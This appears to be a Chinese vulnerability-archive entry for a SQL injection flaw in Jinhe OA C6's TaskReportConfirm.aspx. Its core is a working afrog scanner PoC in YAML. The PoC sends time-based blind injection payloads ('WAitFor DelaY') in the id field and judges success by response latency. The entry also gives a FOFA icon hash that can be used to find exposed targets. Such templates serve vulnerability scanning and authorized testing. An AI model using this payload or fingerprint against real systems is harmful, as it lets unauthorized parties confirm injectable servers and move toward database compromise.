---
title: 'jinhe-oa-taskreportconfirm-sqli: 金和OA-TaskReportConfirm.aspx存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-taskreportconfirm-sqli.yaml
biupoc_url: https://poc.biu.life/ti/_riMbnZcJDWWNzfYlmNX44bLhqiCb9d5nSozpwcuNl11dIXNqmFvHPV6SaE2FJMCaYcPSMW-tfmHry3JJeJaLS-Sv2O0c_JwkLM1Y5eOWarejfwElDtpksLKYg7auSHO0WCeFmjGIw
references:
- https://mrxn.net/jswz/jhsoft-TaskReportConfirm-id-sqli.html
- https://www.wlaqsys.com/archives/11809
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://github.com/kk12-30/2025hvv
- https://mrxn.net/jswz/page/16
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/15
---

# jinhe-oa-taskreportconfirm-sqli: 金和OA-TaskReportConfirm.aspx存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_riMbnZcJDWWNzfYlmNX44bLhqiCb9d5nSozpwcuNl11dIXNqmFvHPV6SaE2FJMCaYcPSMW-tfmHry3JJeJaLS-Sv2O0c_JwkLM1Y5eOWarejfwElDtpksLKYg7auSHO0WCeFmjGIw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和OA C6 ATaskReportConfirm.aspx SQL注入漏洞fofa: icon_hash="1259797304"

## PoC

```yaml
id: jinhe-oa-taskreportconfirm-sqli

info:
  name: 金和OA-TaskReportConfirm.aspx存在SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    金和OA C6 ATaskReportConfirm.aspx SQL注入漏洞
    fofa: icon_hash="1259797304"
  reference:
    - https://mrxn.net/jswz/jhsoft-AddTask-sqli-xxe.html
  tags: jinhe,oa,sqli
  created: 2025/08/19

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: POST
      path: /c6/Jhsoft.Web.dailytaskmanage/TaskReportConfirm.aspx/
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        id='WAitFor DelaY'0:0:5'--
    expression: response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r1:
    request:
      method: POST
      path: /c6/Jhsoft.Web.dailytaskmanage/TaskReportConfirm.aspx/
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        id='WAitFor DelaY'0:0:10'--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_jinhe-oa-taskreportconfirm-sqli-金和oa-taskreportconfirm-aspx存在sql注入漏洞.yaml`](../../pocs/2025/2025_jinhe-oa-taskreportconfirm-sqli-金和oa-taskreportconfirm-aspx存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-taskreportconfirm-sqli.yaml
- https://mrxn.net/jswz/jhsoft-TaskReportConfirm-id-sqli.html
- https://www.wlaqsys.com/archives/11809
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://github.com/kk12-30/2025hvv
- https://mrxn.net/jswz/page/16
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/15
